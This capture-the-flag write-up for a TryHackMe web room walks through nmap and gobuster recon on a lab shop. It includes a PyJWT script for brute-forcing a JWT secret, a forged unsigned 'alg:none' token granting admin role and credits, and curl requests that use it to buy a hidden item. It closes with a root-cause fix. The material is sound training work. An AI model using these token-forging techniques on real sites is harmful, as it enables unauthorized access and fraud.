```
 ████████╗██████╗ ██╗   ██╗██╗  ██╗███████╗ █████╗ ██████╗ ████████╗███╗   ███╗███████╗
 ╚══██╔══╝██╔══██╗╚██╗ ██╔╝██║  ██║██╔════╝██╔══██╗██╔══██╗╚══██╔══╝████╗ ████║██╔════╝
    ██║   ██████╔╝ ╚████╔╝ ███████║█████╗  ███████║██████╔╝   ██║   ██╔████╔██║█████╗
    ██║   ██╔══██╗  ╚██╔╝  ██╔══██║██╔══╝  ██╔══██║██╔══██╗   ██║   ██║╚██╔╝██║██╔══╝
    ██║   ██║  ██║   ██║   ██║  ██║███████╗██║  ██║██║  ██║   ██║   ██║ ╚═╝ ██║███████╗
    ╚═╝   ╚═╝  ╚═╝   ╚═╝   ╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝   ╚═╝   ╚═╝     ╚═╝╚══════╝
```

# > FIELD_NOTES :: TryHeartMe
**Target class:** Web Exploitation — Session/Trust Boundary Bypass
**Difficulty:** Easy
**Category:** Web
**Operator:** Kyle.exe
**Status:** `[COMPLETE]`
**Flag:** `THM{[REDACTED]}`

---

## `0x00` — BRIEFING

```
FROM: TryHackMe
TO:   You
SUBJECT: The TryHeartMe shop is open for business.

Can you find a way to purchase the hidden "Valenflag" item?
Access: http://MACHINE_IP:5000
```

A Valentine's-themed web shop. Flowers, chocolates, love letters, credits-based
checkout, top-ups disabled. Somewhere behind the counter sits an item nobody's
supposed to be able to afford: **ValenFlag**.

---

## `0x01` — RECON

Standard sweep first.

```bash
nmap 10.128.158.76
```

```
PORT     STATE SERVICE
22/tcp   open  ssh
5000/tcp open  upnp
```

Flask dev server smell all over port 5000. Directory brute-force next:

```bash
gobuster dir -u http://10.128.158.76:5000 \
  -w /usr/share/wordlists/custom/seclists/Discovery/Web-Content/common.txt \
  -x php,txt,html -t 40
```

```
account   (302) --> /login?next=/account
admin     (302) --> /login?next=/admin
login     (200)
register  (200)
```

Two gated routes worth remembering immediately: `/account` and `/admin`.
Both bounce anonymous requests to `/login`. Products live under
`/product/<slug>` — a dynamic route, invisible to `common.txt`, and
conspicuously **not linked anywhere in the homepage nav**. The shop lists
four items (`rose-bouquet`, `heart-choco`, `strawberry-dip`, `love-letter`).
No `valenflag`. It's hidden by omission, not by access control — a
distinction that turns out to matter a lot.

Static JS (`/static/js/app.js`) was checked for client-side purchase logic
or leaked endpoint names — turned out to be a harmless toast-dismiss script.
No shortcuts there.

---

## `0x02` — ESTABLISHING A FOOTHOLD

Top-ups are offline, so credits can't be bought normally. Registered a
throwaway account to see what a legitimate session looks like:

```bash
curl -s -c cookies.txt -X POST http://10.128.158.76:5000/register \
  -d "email=kyle@thm.local&password=password123" -L
```

`/account` confirmed: **0 credits**, role `user`. Dead end for a straight
purchase — the real target is the trust logic behind checkout, not the
credit balance itself.

---

## `0x03` — THE TOKEN

`cookies.txt` revealed two cookies: a standard Flask `session` (flash
messages only) and a second, much heavier cookie — `tryheartme_jwt`.
Decoding it:

```bash
echo "$JWT" | cut -d. -f1 | base64 -d   # header
echo "$JWT" | cut -d. -f2 | base64 -d   # payload
```

```json
{"alg":"HS256","typ":"JWT"}
{"email":"kyle@thm.local","role":"user","credits":0,"iat":...,"theme":"valentine"}
```

There it is. `role` and `credits` — the exact two values that gate
everything in this app — sitting in plaintext inside a client-held token.
If the server trusts these claims on every request instead of re-checking
them server-side, the session itself becomes the attack surface.

**First angle — crack the HMAC secret.** Wrote a quick PyJWT-based brute
forcer and threw two wordlists at it:

```python
import jwt, sys
token = "..."
with open(sys.argv[1], errors="ignore") as f:
    for line in f:
        secret = line.strip()
        try:
            print(jwt.decode(token, secret, algorithms=["HS256"]))
            sys.exit(0)
        except Exception:
            continue
```

```bash
python3 crack_jwt.py rockyou.txt                    # [-] not found
python3 crack_jwt.py scraped-JWT-secrets.txt         # [-] not found
```

Both came back empty. The secret wasn't a common password or a
publicly-known leaked JWT key. Time to stop guessing the lock and check
whether the lock is even being checked at all.

---

## `0x04` — ALG:NONE

JWT's algorithm is itself a client-supplied header field. A well-known
weakness in loosely-implemented verifiers: if the server doesn't hard-pin
the expected algorithm, an attacker can set `"alg": "none"`, strip the
signature entirely, and some libraries will happily decode the payload as
"verified" anyway.

Forged a token with elevated claims and no signature:

```python
import jwt
payload = {
    "email": "kyle@thm.local",
    "role": "admin",
    "credits": 999999,
    "theme": "valentine"
}
token = jwt.encode(payload, key="", algorithm="none")
print(token)
```

```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.
eyJlbWFpbCI6Imt5bGVAdGhtLmxvY2FsIiwicm9sZSI6ImFkbWluIiwiY3JlZGl0cyI6OTk5OTk5LCJ0aGVtZSI6InZhbGVudGluZSJ9.
```
*(no third segment — no signature at all)*

Swapped it straight into the cookie header:

```bash
curl -s -b "tryheartme_jwt=$NEW_JWT" http://10.128.158.76:5000/account
```

```
Email:   kyle@thm.local
Credits: 999999
```

Accepted. No signature, no verification, full trust. An **Admin** link
appeared in the nav — the server was rendering UI conditionally based on
the same unverified `role` claim.

---

## `0x05` — ADMIN PORTAL → VALENFLAG

```bash
curl -s -b "tryheartme_jwt=$NEW_JWT" http://10.128.158.76:5000/admin
```

```
Admin Portal
"Staff session detected. Staff can purchase the ValenFlag item."
-> /product/valenflag
```

There's the hidden item, gated only by the `role` claim we just forged.

```bash
curl -s -b "tryheartme_jwt=$NEW_JWT" http://10.128.158.76:5000/product/valenflag
```

```
ValenFlag — 777 credits
POST /buy/valenflag
```

777 credits, comfortably inside our forged 999,999 balance.

```bash
curl -s -i -b "tryheartme_jwt=$NEW_JWT" -X POST http://10.128.158.76:5000/buy/valenflag
```

```
HTTP/1.1 302 FOUND
Location: /receipt/valenflag
Set-Cookie: tryheartme_jwt=<new, properly HS256-signed token, credits=999222>
```

Interesting detail: on a *successful, server-processed* purchase, the app
re-issues a legitimately signed HS256 token reflecting the real deducted
balance — confirming the backend does have proper signing logic, it just
never enforces which algorithm a client is allowed to present on the way
in. The forged `none` token was enough to walk through the front door;
the app did the rest.

---

## `0x06` — RECEIPT

```bash
curl -s -b "tryheartme_jwt=$NEW_JWT2" http://10.128.158.76:5000/receipt/valenflag
```

```
Order:      ValenFlag
Price:      777 credits
Remaining:  999222
Account:    kyle@thm.local

Voucher: ValenFlag redeemed
THM{[REDACTED]}
```

**Flag captured.**

---

## `0x07` — ROOT CAUSE

- Sensitive authorization state (`role`, `credits`) was stored client-side
  in a JWT and trusted directly by the server on read.
- The JWT verifier did not pin the expected algorithm, allowing a
  client-supplied `"alg": "none"` to bypass signature verification
  entirely (CWE-347: Improper Verification of Cryptographic Signature).
- Privilege (`role: admin`) and business logic (`credits`) should never be
  derived from an unverified or client-controlled token; server-side
  session state or a strictly-pinned, properly-verified JWT (`algorithms=["HS256"]`
  enforced, never accepting `alg` from the token header) closes this.

## `0x08` — TOOLING USED

`nmap` · `gobuster` · `curl` · `python3` + `PyJWT` (custom crack + forge scripts)

---

*End of transmission. — Kyle.exe*
